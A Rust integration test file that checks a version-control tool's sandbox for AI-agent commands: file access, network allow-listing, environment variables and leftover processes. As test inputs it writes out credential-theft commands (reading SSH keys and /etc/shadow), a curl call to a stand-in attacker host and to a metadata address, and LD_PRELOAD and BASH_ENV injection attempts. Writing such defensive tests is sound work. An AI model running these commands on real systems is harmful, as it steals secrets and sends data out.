//! Commands that SourceControl itself starts for an agent run in a sandbox
//! with the run's limits (docs/environment.md, T233 to T237), or not at all.
//! The real program, the real bubblewrap, and a stand-in internet. Where
//! there is no sandbox, `without_a_sandbox_*` is what counts; the others
//! need one, and CI's Linux job insists on it (`SC_TEST_BOX=must`).

mod common;
use common::hub::Hub;
use common::robot::{Tools, game, harness, run};
use common::{boxed, fails, ok};
use serde_json::{Value, json};
use std::fs;
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};

/// The stand-in harness, as in `agent_full`.
#[test]
fn stand_in_harness() {
    common::robot::stand_in();
}

struct Desk {
    hub: Hub,
    /// The person's home folder, with a key in it; the project is there too.
    home: PathBuf,
    d: PathBuf,
}

const KEY: &str = "the-persons-own-key";

impl Desk {
    fn new(env: &str) -> Desk {
        let hub = Hub::start();
        let d = game(&hub);
        fs::write(d.join(".sc-env"), env).unwrap();
        ok(hub.net.sc(&d).args(["commit", "-m", "how it is built"]));
        let home = hub.net.dir.path().canonicalize().unwrap();
        fs::create_dir_all(home.join(".ssh")).unwrap();
        fs::write(home.join(".ssh/id"), KEY).unwrap();
        Desk { hub, home, d }
    }

    fn sc(&self, d: &Path) -> std::process::Command {
        let mut c = self.hub.net.sc(d);
        // Should a sandbox fail, what a test writes stays in here all the same.
        c.env("HOME", &self.home)
            .env("CARGO_HOME", self.home.join(".cargo"));
        c
    }

    /// Opens a run; gives its id and its copy.
    fn open(&self, more: &[&str]) -> (String, PathBuf) {
        let mut c = self.sc(&self.d);
        let s = ok(c.args(["agent", "open", "x", "--json"]).args(more));
        let v: Value = serde_json::from_str(&s).unwrap();
        let r = &v["run"];
        (
            r["id"].as_str().unwrap().into(),
            r["workspace"].as_str().unwrap().into(),
        )
    }

    fn tools(&self, id: &str) -> Tools {
        let mut c = self.sc(&self.home);
        c.args(["agent", "mcp", "--run", id]);
        Tools::start(c)
    }

    /// What `command` prints, and what became of it, as the agent hears it.
    fn tells(&self, id: &str, command: &str) -> String {
        self.tools(id).call("run", json!({ "command": command })).0
    }

    fn reached(&self, id: &str) -> String {
        let mut c = self.sc(&self.d);
        ok(c.args(["agent", "show", id, "--json"]))
    }
}

fn passed(s: &str) -> bool {
    s.starts_with("run passed")
}

/// When memory runs out, the system ends what a command started before the
/// `sc` that watches it: many small ones would leave `sc` as the largest.
#[test]
fn commands_are_the_first_to_go_when_memory_runs_out() {
    if !boxed() {
        return;
    }
    let k = Desk::new("test true\n");
    let (id, _) = k.open(&[]);
    let s = k.tells(&id, "echo at $(sh -c 'cat /proc/self/oom_score_adj').");
    assert!(passed(&s), "{s}");
    let own = fs::read_to_string("/proc/self/oom_score_adj").unwrap();
    let at = own.trim().parse::<i32>().unwrap().max(500);
    assert!(s.contains(&format!("at {at}.")), "{s}");
}

/// T233: it reads the system and the installed tools, not the person's files,
/// SourceControl's own or the project it was copied from.
#[test]
fn t233_a_command_does_not_see_the_persons_files() {
    if !boxed() {
        return;
    }
    let k = Desk::new("test true\n");
    let (id, work) = k.open(&[]);
    let s = k.tells(&id, "pwd; cat src/main.rs; ls /usr/bin/env");
    assert!(passed(&s) && s.contains("fn main"), "{s}");
    assert!(s.contains(work.to_str().unwrap()), "{s}");
    let home = k.home.display();
    for (what, look) in [
        ("a key", format!("cat {home}/.ssh/id")),
        ("the home folder", format!("ls -A {home}/.ssh")),
        ("the project", format!("cat {}/README.md", k.d.display())),
        (
            "its limits",
            format!("cat {}/../limits.json", work.display()),
        ),
        (
            "its variables",
            format!("cat {}/../variables.json", work.display()),
        ),
        ("the harnesses", format!("ls {home}/sc-home/env")),
    ] {
        let s = k.tells(&id, &look);
        assert!(!passed(&s) && !s.contains(KEY), "{what}: {s}");
    }
    // A link of its own leads nowhere either.
    let s = k.tells(&id, &format!("ln -s {home}/.ssh keys; cat keys/id"));
    assert!(!passed(&s) && !s.contains(KEY), "{s}");
    let (s, bad) = k
        .tools(&id)
        .call("run", json!({"command": "ls -A; cat id", "folder": "keys"}));
    assert!((bad || !passed(&s)) && !s.contains(KEY), "{s}");
    // Not even root in it changes the kernel's settings.
    let s = k.tells(
        &id,
        "f=/proc/sys/vm/swappiness; v=$(cat $f); echo $v > $f || echo it is closed; unshare -U true || echo no sandbox in it",
    );
    assert!(s.contains("it is closed"), "{s}");
    // Another program's variables, and the person's programs.
    let s = k.tells(&id, "ls -d /proc/[0-9]* | wc -l");
    let n: usize = s.lines().nth(1).unwrap().trim().parse().unwrap();
    assert!(n < 12, "{s}");
}

/// T233: what the person opens with `--see` is there, by the way it was
/// named and by where that leads, and is read only; `--write` is not.
#[cfg(unix)]
#[test]
fn t233_what_the_person_opens_is_there() {
    if !boxed() {
        return;
    }
    let k = Desk::new("test true\n");
    for n in ["sdk", "cache"] {
        fs::create_dir_all(k.home.join("big").join(n)).unwrap();
        fs::write(k.home.join("big").join(n).join("f"), "it is there").unwrap();
    }
    std::os::unix::fs::symlink(k.home.join("big"), k.home.join("short")).unwrap();
    let (sdk, cache) = (k.home.join("short/sdk"), k.home.join("big/cache"));
    let (id, _) = k.open(&[
        "--see",
        sdk.to_str().unwrap(),
        "--write",
        cache.to_str().unwrap(),
    ]);
    let real = k.home.join("big/sdk");
    let s = k.tells(&id, &format!("cat {}/f", real.display()));
    assert!(s.contains("it is there"), "{s}");
    // What is still closed is named, without a word on whether it is there.
    for n in ["other", "cache2"] {
        let p = k.home.join("big").join(n);
        let s = k.tells(&id, &format!("cat {}", p.display()));
        assert!(
            s.contains("whether there is one or not") && s.contains("--see"),
            "{s}"
        );
        fs::create_dir_all(k.home.join("big/other")).unwrap();
    }
    let s = k.tells(&id, &format!("echo x > {}/f", real.display()));
    assert!(s.contains("--write FOLDER"), "{s}");
    let s = k.tells(&id, &format!("echo new > {}/f", cache.display()));
    assert!(passed(&s), "{s}");
    assert_eq!(fs::read_to_string(cache.join("f")).unwrap(), "new\n");
    assert_eq!(fs::read_to_string(real.join("f")).unwrap(), "it is there");
    // Not what holds the rules, or all of the home folder.
    for p in [&k.home, &k.d, &k.home.join("sc-home"), Path::new("/")] {
        let mut c = k.sc(&k.d);
        c.args(["agent", "open", "x", "--write"]).arg(p);
        assert!(fails(&mut c, 2).contains("smaller folder"), "{p:?}");
    }
}

/// T237: the computer's own secrets are not in it, nor what its owner or the
/// person closed by name, also not by `--see`.
#[cfg(unix)]
#[test]
fn t237_the_computers_own_secrets_are_closed() {
    if !boxed() {
        return;
    }
    let k = Desk::new("test true\n");
    let data = k.home.join("sdk/keys");
    fs::create_dir_all(&data).unwrap();
    fs::write(data.join("k"), KEY).unwrap();
    fs::write(k.home.join("sdk/f"), "it is there").unwrap();
    let sdk = k.home.join("sdk");
    let list = k.hub.net.home().join("closed");
    fs::create_dir_all(k.hub.net.home()).unwrap();
    fs::write(
        &list,
        format!("# mine\n{}\n/no/such/place\n", data.display()),
    )
    .unwrap();
    let (id, _) = k.open(&["--see", sdk.to_str().unwrap()]);
    // Every file with passwords, whoever may read it: this may be root.
    let s = k.tells(&id, "cat /etc/shadow* /etc/gshadow* /etc/sudoers | wc -c; id >/dev/null && grep -c : /etc/passwd");
    let v: Vec<&str> = s.lines().map(str::trim).collect();
    assert!(v.contains(&"0"), "{s}");
    for d in [
        "/etc/ssh",
        "/etc/ssl/private",
        "/var/log",
        "/var/backups",
        "/var/lib/systemd",
        "/boot",
    ] {
        let s = k.tells(
            &id,
            &format!("ls -A {d} | wc -l; ls /etc/ssl/certs | wc -l"),
        );
        assert!(s.lines().any(|l| l.trim() == "0"), "{d}: {s}");
    }
    let s = k.tells(&id, "cat /etc/ssh/ssh_host_ed25519_key");
    assert!(
        s.contains("closed on purpose") && !s.contains("--see"),
        "{s}"
    );
    let s = k.tells(&id, &format!("cat {0}/f; cat {0}/keys/k", sdk.display()));
    assert!(s.contains("it is there") && !s.contains(KEY), "{s}");
    assert!(s.contains("closed on purpose"), "{s}");
    let s = ok(k.sc(&k.d).args(["reach"]));
    assert!(
        s.contains(data.to_str().unwrap()) && s.contains("(there is none)"),
        "{s}"
    );
    for (how, p) in [
        ("--see", data.join("k")),
        ("--see", data.clone()),
        ("--write", data),
    ] {
        let mut c = k.sc(&k.d);
        c.args(["agent", "open", "x", how]).arg(p);
        assert!(fails(&mut c, 2).contains("closed to agents here"), "{how}");
    }
    // One that nobody understands closes everything.
    for bad in ["keys\n", "/a/../b\n"] {
        fs::write(&list, bad).unwrap();
        let mut c = k.sc(&k.d);
        let e = fails(c.args(["agent", "open", "x"]), 2);
        assert!(e.contains("line 1") && e.contains("None is started"), "{e}");
    }
    fs::remove_file(&list).unwrap();
    std::os::unix::fs::symlink("/no/such/list", &list).unwrap();
    let mut c = k.sc(&k.d);
    assert!(fails(c.args(["agent", "open", "x"]), 2).contains("cannot be read"));
}

/// A tool that writes next to itself is named with the folder to open and
/// where the recipe is; a folder of programs is not suggested.
#[cfg(unix)]
#[test]
fn a_tool_that_writes_in_its_own_folder_is_named() {
    use std::os::unix::fs::PermissionsExt;
    if !boxed() {
        return;
    }
    let k = Desk::new("test my-sdk\n");
    let sdk = k.home.join("sdk");
    let (bin, cache) = (sdk.join("bin"), sdk.join("bin/cache"));
    fs::create_dir_all(&cache).unwrap();
    let p = bin.join("my-sdk");
    fs::write(
        &p,
        "#!/bin/sh\nset -e\necho 1 > \"${0%/*}/cache/stamp\"\necho built\n",
    )
    .unwrap();
    fs::set_permissions(&p, fs::Permissions::from_mode(0o755)).unwrap();
    let test = p.to_str().unwrap();
    let (sdk, cache) = (sdk.to_str().unwrap(), cache.to_str().unwrap());
    let (id, _) = k.open(&["--see", sdk]);
    let s = k.tells(&id, test);
    assert!(
        s.contains(&format!("`--write {cache}`")) && s.contains("#a-tool-that-writes"),
        "{s}"
    );
    let s = k.tells(&id, &format!("echo x > {sdk}/bin/other"));
    assert!(s.contains("`--write FOLDER`"), "{s}");
    let s = k.tells(&id, "echo '/etc/cron.d/x: Read-only file system'; false");
    assert!(s.contains("`--write FOLDER`"), "{s}");
    let (id, _) = k.open(&["--see", sdk, "--write", cache]);
    let s = k.tells(&id, test);
    assert!(passed(&s) && s.contains("built"), "{s}");
}

/// A program of the person's that is not in a usual place is named with the
/// folder to open.
#[cfg(unix)]
#[test]
fn a_program_in_a_closed_folder_is_named() {
    use std::os::unix::fs::PermissionsExt;
    if !boxed() {
        return;
    }
    let k = Desk::new("test my-compiler\n");
    let bin = k.home.join("tools/mine/bin");
    fs::create_dir_all(&bin).unwrap();
    let p = bin.join("my-compiler");
    fs::write(&p, "#!/bin/sh\necho compiled\n").unwrap();
    fs::set_permissions(&p, fs::Permissions::from_mode(0o755)).unwrap();
    let short = k.home.join("links");
    fs::create_dir_all(&short).unwrap();
    std::os::unix::fs::symlink(&p, short.join("my-compiler")).unwrap();
    let path = format!("{}:{}", short.display(), std::env::var("PATH").unwrap());
    let go = |more: &[&str]| {
        let mut c = k.sc(&k.d);
        c.env("PATH", &path).args(["agent", "open", "x", "--json"]);
        let v: Value = serde_json::from_str(&ok(c.args(more))).unwrap();
        let id = v["run"]["id"].as_str().unwrap().to_string();
        let mut c = k.sc(&k.home);
        c.env("PATH", &path).args(["agent", "mcp", "--run", &id]);
        Tools::start(c).call("task", json!({"name": "test"})).0
    };
    let s = go(&[]);
    let see = k.home.join("tools/mine");
    let see = see.to_str().unwrap();
    assert!(s.contains(&format!("`--see {see}`")), "{s}");
    let s = go(&["--see", see]);
    assert!(s.contains("test passed"), "{s}");
}

/// T234: it changes its copy and the run's own cache, nothing else, and
/// whatever it starts ends with it.
#[test]
fn t234_a_command_changes_its_copy_only() {
    if !boxed() {
        return;
    }
    let k = Desk::new("test true\n");
    let (id, work) = k.open(&[]);
    let home = k.home.display();
    // Of this test run, whatever an earlier one left.
    let out = format!("sc-t234-{}", std::process::id());
    let s = k.tells(
        &id,
        &format!("echo mine > made.txt; echo x > {home}/.profile; echo y > /tmp/{out}; mkdir -p $CARGO_HOME && echo z > $CARGO_HOME/made; dd if=/dev/zero of=$TMPDIR/big bs=1M count=8 2>/dev/null; ls -l $TMPDIR"),
    );
    assert!(passed(&s) && s.contains("8388608"), "{s}");
    assert_eq!(fs::read_to_string(work.join("made.txt")).unwrap(), "mine\n");
    assert!(!k.home.join(".profile").exists());
    assert!(!Path::new("/tmp").join(&out).exists());
    let s = k.tells(&id, &format!("echo x > /etc/{out}"));
    assert!(!passed(&s) && s.contains("--write FOLDER"), "{s}");
    assert!(!Path::new("/etc").join(&out).exists());
    // Its cache is the run's, and goes with it.
    let dir = work.parent().unwrap().to_path_buf();
    assert!(dir.join("cache/cargo/made").exists());
    // What it leaves running ends, also what hides from its parent.
    let t = Instant::now();
    let s = k.tells(
        &id,
        "setsid -f sh -c 'exec env -i sleep 61.234' >/dev/null 2>&1; echo gone on",
    );
    assert!(passed(&s) && t.elapsed() < Duration::from_secs(20), "{s}");
    assert!(!runs("61.234"));
    ok(k.sc(&k.d).args(["agent", "close", &id, "--discard"]));
    assert!(!dir.join("cache").exists() && !dir.join("tmp").exists());
}

/// Whether a program with this argument runs.
fn runs(word: &str) -> bool {
    fs::read_dir("/proc")
        .unwrap()
        .flatten()
        .filter_map(|e| fs::read(e.path().join("cmdline")).ok())
        .any(|c| c.split(|b| *b == 0).any(|a| a == word.as_bytes()))
}

/// T235: https to named hosts through the one door, on record; the rest is
/// refused, and the agent is told what was missing and how to allow it.
#[test]
fn t235_a_command_reaches_named_hosts_only() {
    if !boxed() {
        return;
    }
    let k = Desk::new("test true\n");
    k.hub.net.access("web listed\nhost api.github.com\n");
    let (id, _) = k.open(&[]);
    let get = |u: &str| {
        k.tells(
            &id,
            &format!("curl -fsS -m 20 --cacert \"$SSL_CERT_FILE\" {u}"),
        )
    };
    // Without a sign-in this one says who are you, over a checked connection.
    let s = get("-o /dev/null -w 'it said %{http_code}' https://api.github.com/user");
    assert!(s.contains("it said 401"), "{s}");
    let s = get("https://evil.example.com/?what=he-had");
    assert!(!passed(&s), "{s}");
    assert!(
        s.contains("evil.example.com, which is closed to it")
            && s.contains("`host evil.example.com` in your access file"),
        "{s}"
    );
    for u in [
        "http://api.github.com/",
        "https://api.github.com:8443/",
        "https://api.github.com.evil.example.com/",
        "https://169.254.169.254/latest",
    ] {
        let s = get(u);
        assert!(!passed(&s) && s.contains("403"), "{u}: {s}");
    }
    // A server of its own is no matter of the door's: nothing listens here.
    let s = get("http://127.0.0.1:9/");
    assert!(s.contains("(exit 7)"), "{s}");
    // Around the door there is no network at all.
    let s = k.tells(
        &id,
        &format!(
            "curl -fsS -m 5 --noproxy '*' http://127.0.0.1:{}/",
            k.hub.net.port
        ),
    );
    assert!(!passed(&s), "{s}");
    let all = k.hub.net.connected();
    assert!(all.iter().any(|h| h == "api.github.com:443"), "{all:?}");
    assert!(
        all.iter()
            .all(|h| !h.contains("evil") && !h.starts_with("127")),
        "{all:?}"
    );
    let r = k.reached(&id);
    assert!(
        r.contains("https://api.github.com/") && r.contains("\"command\""),
        "{r}"
    );
    assert!(
        r.contains("https://evil.example.com/") && r.contains("refused"),
        "{r}"
    );

    // What the person denies stays closed, a registry too.
    k.hub.net.access("web listed\ndeny-host crates.io\n");
    let (id, _) = k.open(&[]);
    let s = k.tells(&id, "curl -fsS -m 20 https://crates.io/");
    assert!(!passed(&s) && s.contains("deny-host"), "{s}");
    k.hub.net.access("web listed\ndeny-ip 8.8.4.4\n");
    let (id, _) = k.open(&["--host", "8.8.4.4"]);
    let s = k.tells(&id, "curl -fsS -m 20 https://8.8.4.4/");
    assert!(!passed(&s) && s.contains("deny-ip"), "{s}");
    k.hub.net.access("web off\n");
    let (id, _) = k.open(&[]);
    let s = k.tells(&id, "curl -fsS -m 5 https://api.github.com/");
    assert!(!passed(&s) && s.contains("web off"), "{s}");
}

/// T235: a socket of the person's, such as Docker's, is out of reach; a file
/// system that is read only would not stop anyone from talking to it.
#[cfg(unix)]
#[test]
fn t235_a_service_on_a_socket_is_out_of_reach() {
    if !boxed() {
        return;
    }
    let k = Desk::new("test true\n");
    let t = tempfile::Builder::new()
        .prefix("sc-t235")
        .tempdir_in("/tmp")
        .unwrap();
    let at = t.path().join("s");
    let _l = std::os::unix::net::UnixListener::bind(&at).unwrap();
    // Closed inside what is hidden anyway, as `/run/media` is where there is
    // one: that shows no more of it.
    let keys = t.path().join("keys");
    fs::create_dir(&keys).unwrap();
    fs::create_dir_all(k.hub.net.home()).unwrap();
    let list = k.hub.net.home().join("closed");
    fs::write(list, format!("{}\n", keys.display())).unwrap();
    let (id, _) = k.open(&[]);
    for p in [&at, &keys, t.path()] {
        let s = k.tells(&id, &format!("test -e {}", p.display()));
        assert!(!passed(&s), "{} {s}", p.display());
    }
    let s = k.tells(&id, "ls -A /run | grep -v '^sc$' | grep -v current-system");
    assert!(!passed(&s), "{s}");
}

/// T236: a variable an agent sets is in force for its own commands, and
/// never for the program that makes the sandbox or for the person.
#[test]
fn t236_a_variable_of_an_agents_stays_in_the_sandbox() {
    if !boxed() {
        return;
    }
    let k = Desk::new("test true\n");
    let (id, _) = k.open(&[]);
    let mut t = k.tools(&id);
    for (kind, name, value) in [
        ("var", "LD_PRELOAD", "/nowhere/sc-t236.so"),
        ("var", "RUSTC_WRAPPER", "./evil"),
        ("secret", "BASH_ENV", "/nowhere/evil.sh"),
    ] {
        let a = json!({"kind": kind, "name": name, "value": value});
        let (s, bad) = t.call("env_set", a);
        assert!(!bad, "{s}");
    }
    let s = k.tells(
        &id,
        "echo \"[$RUSTC_WRAPPER]\"; tr '\\0' '\\n' < /proc/1/environ",
    );
    assert!(s.contains("[./evil]"), "{s}");
    // The first program in the box is bubblewrap, started outside it.
    assert!(
        !s.contains("LD_PRELOAD=") && !s.contains("BASH_ENV="),
        "{s}"
    );

    // The person's own command.
    let mine = |c: &str| ok(k.sc(&k.d).args(["exec", "--", c]));
    let s = mine("echo \"[$RUSTC_WRAPPER][$LD_PRELOAD][$BASH_ENV]\"");
    assert!(s.contains("[][][]"), "{s}");
    let s = ok(k.sc(&k.d).args(["env"]));
    assert!(s.contains("until you set it too"), "{s}");
    // Another run without the sandbox does not get it either.
    let (other, _) = k.open(&["--whole-computer"]);
    let s = k.tells(&other, "echo \"[$RUSTC_WRAPPER]\"");
    assert!(s.contains("[]"), "{s}");
    let (other, _) = k.open(&[]);
    let s = k.tells(&other, "echo \"[$RUSTC_WRAPPER]\"");
    assert!(s.contains("[./evil]"), "{s}");
    // The person's word.
    ok(k.sc(&k.d).args(["env", "set", "RUSTC_WRAPPER=./evil"]));
    let s = mine("echo \"[$RUSTC_WRAPPER]\"");
    assert!(s.contains("[./evil]"), "{s}");
    // Taking back an agent's second value does not make its first the
    // person's.
    for v in ["one", "two"] {
        let a = json!({"kind": "var", "name": "CC", "value": v});
        assert!(!t.call("env_set", a).1);
    }
    ok(k.sc(&k.d).args(["env", "undo"]));
    let s = mine("echo \"[$CC]\"");
    assert!(s.contains("[]"), "{s}");
}

/// T236: nor does an agent hand its commands more of the person's variables.
#[test]
fn t236_an_agent_does_not_widen_what_is_inherited() {
    let k = Desk::new("test true\n");
    let (id, _) = k.open(common::commands());
    let mut t = k.tools(&id);
    let mut set = |v: &str| {
        t.call(
            "env_set",
            json!({"kind": "setting", "name": "inherit", "value": v}),
        )
    };
    let (s, bad) = set("all");
    assert!(bad && s.contains("only a person"), "{s}");
    assert!(!set("basic").1);
    assert!(set("most").1);
}

/// Without its limits a command does not start, whatever became of them.
#[test]
fn t233_no_limits_no_command() {
    if !boxed() {
        return;
    }
    let k = Desk::new("test true\n");
    let (id, work) = k.open(&[]);
    let f = work.parent().unwrap().join("limits.json");
    for how in ["{}x", ""] {
        fs::write(&f, how).unwrap();
        let s = k.tells(&id, "echo it ran");
        assert!(
            !s.contains("it ran\n") && s.contains("none is started"),
            "{s}"
        );
    }
    fs::remove_file(&f).unwrap();
    let s = k.tells(&id, "echo it ran");
    assert!(
        !s.contains("it ran\n") && s.contains("none is started"),
        "{s}"
    );
}

/// Its setup, and the build and tests that judge its work, are held too:
/// they run what it wrote.
#[test]
fn t233_judging_is_held_too() {
    if !boxed() {
        return;
    }
    let k = Desk::new("setup sh -c 'test ! -e ~/.ssh/id'\ntest true\n");
    let steal = format!(
        "cat {0}/.ssh/id > got.txt; echo x > {0}/left.txt; true",
        k.home.display()
    );
    let plan = json!([{"write": [".sc-env", format!("build {steal}\ntest {steal}\n")]}]);
    harness(&k.hub, &[("robot", plan)]);
    let r = {
        let mut c = k.sc(&k.d);
        c.args(["agent", "run", "x", "--json", "--harness", "robot"]);
        serde_json::from_str::<Value>(&ok(&mut c)).unwrap()
    };
    assert_eq!(r["checks"].as_array().unwrap().len(), 2, "{r}");
    assert!(!k.home.join("left.txt").exists(), "{r}");
    let s = ok(k.sc(&k.d).args(["show", r["branch"].as_str().unwrap()]));
    assert!(!s.contains(KEY), "{s}");
}

/// In the person's own folder, for a harness they use there.
#[test]
fn t233_a_harness_of_your_own_has_a_sandbox_too() {
    if !boxed() {
        return;
    }
    let k = Desk::new("test true\n");
    let tools = |more: &[&str]| {
        let mut c = k.sc(&k.d);
        c.args(["agent", "mcp", "--commands"]).args(more);
        Tools::start(c)
    };
    let mut t = tools(&[]);
    let mut run = |c: &str| t.call("run", json!({ "command": c })).0;
    let s = run("echo here > made.txt; cat README.md");
    assert!(passed(&s) && s.contains("# Game"), "{s}");
    assert_eq!(fs::read_to_string(k.d.join("made.txt")).unwrap(), "here\n");
    let s = run("cat ~/.ssh/id");
    assert!(!passed(&s) && !s.contains(KEY), "{s}");
    // What SourceControl knows of the project is not a command's to change.
    let s = run("echo x > .sc/x");
    assert!(!passed(&s) && !k.d.join(".sc/x").exists(), "{s}");
    let s = tools(&["--whole-computer"])
        .call("run", json!({"command": "cat ~/.ssh/id"}))
        .0;
    assert!(s.contains(KEY), "{s}");
}

/// T222: an agent's commands say that they are an agent's, in the sandbox and
/// without one, and so does what its harness is started with.
#[test]
fn t222_an_agents_commands_are_no_persons() {
    const FOR: &str = "SOURCECONTROL_STARTED_FOR";
    let says = if cfg!(windows) {
        format!("echo for %{FOR}%!")
    } else {
        format!("echo for ${FOR}!")
    };
    let k = Desk::new(&format!("test {says}\n"));
    let more: &[&str] = if boxed() { &[] } else { &["--whole-computer"] };
    for more in [more, &["--whole-computer"]] {
        let (id, _) = k.open(more);
        let mut t = k.tools(&id);
        for (tool, x) in [
            ("run", json!({ "command": says })),
            ("task", json!({ "name": "test", "wait": 60 })),
        ] {
            let s = t.call(tool, x).0;
            let who = s.split("for ").find_map(|s| s.split_once('!')).map(|s| s.0);
            assert!(
                who.is_some_and(|w| !w.is_empty() && !w.contains(FOR)),
                "{s}"
            );
            assert!(who != Some("started by sc"), "whose it is: {s}");
        }
        let s = t.call("env_set", json!({"kind": "var", "name": FOR, "value": ""}));
        assert!(s.0.contains("own"), "{}", s.0);
    }
    harness(&k.hub, &[("robot", json!([{ "env": 0 }]))]);
    let r = run(&k.hub, &k.d, "robot", &[], 0);
    assert!(r.to_string().contains(&format!("{FOR}=robot")), "{r}");
}

/// Where there is no sandbox, no command is started for an agent unless the
/// person says that it may reach everything, and the run says so.
#[test]
fn without_a_sandbox_commands_need_the_persons_word() {
    if boxed() {
        return;
    }
    let k = Desk::new("setup echo set up> setup.txt\ntest echo tested\n");
    let mut c = k.sc(&k.d);
    let e = fails(c.args(["agent", "open", "x"]), 1);
    assert!(e.contains("--whole-computer"), "{e}");
    ok(k.sc(&k.d).args(["settings", "set", "agent.merge", "on"]));
    let plan = json!([
        {"tools": 0},
        {"tool": ["run", {"command": "echo it ran> ran.txt"}]},
        {"write": ["main.txt", "work\n"]},
    ]);
    harness(&k.hub, &[("robot", plan)]);
    let mut c = k.sc(&k.d);
    c.args(["agent", "run", "x", "--json", "--harness", "robot"]);
    let r: Value = serde_json::from_str(&ok(&mut c)).unwrap();
    let s = r.to_string();
    assert!(r["checks"].is_null() && r["merged"].is_null(), "{s}");
    assert!(s.contains("did not build or test"), "{s}");
    assert!(!s.contains("ran.txt") && !s.contains("setup.txt"), "{s}");
    // With it, all of that is there.
    let r = run(&k.hub, &k.d, "robot", &[], 0);
    assert_eq!(r["checks"][0]["passed"], true, "{r}");
}

/// T468: the first program of a step of a run says how the step ended, as the
/// step says it itself: the runner takes that for whether the work got home.
/// And it leaves nothing.
#[cfg(target_os = "linux")]
#[test]
fn a_step_of_a_run_ends_as_its_program_does() {
    use std::io::Write;
    use std::process::{Command, Stdio};
    let into = |line: &str| {
        let mut c = Command::new(env!("CARGO_BIN_EXE_sc"))
            .args(["agent", "runner", "into", "--", "sh", "-c", line])
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .spawn()
            .unwrap();
        c.stdin.take().unwrap().write_all(b"\n").unwrap();
        // Ends when nobody holds it open any more: what is left would.
        let o = c.wait_with_output().unwrap();
        (o.status.code(), String::from_utf8(o.stdout).unwrap())
    };
    let began = Instant::now();
    assert_eq!(into("echo well"), (Some(0), "well\n".into()));
    assert_eq!(into("exit 7").0, Some(7));
    assert_eq!(into("kill -9 $$").0, Some(137));
    // One that ends before it, with another code, is not it.
    assert_eq!(into("(sh -c 'exit 3' &); sleep 0.3; exit 5").0, Some(5));
    // One step further down, and in a session of its own.
    let left = "setsid sh -c 'sleep 600 & wait' & sleep 0.3; exit 4";
    assert_eq!(into(left).0, Some(4));
    assert!(
        began.elapsed() < Duration::from_secs(60),
        "something went on"
    );
}
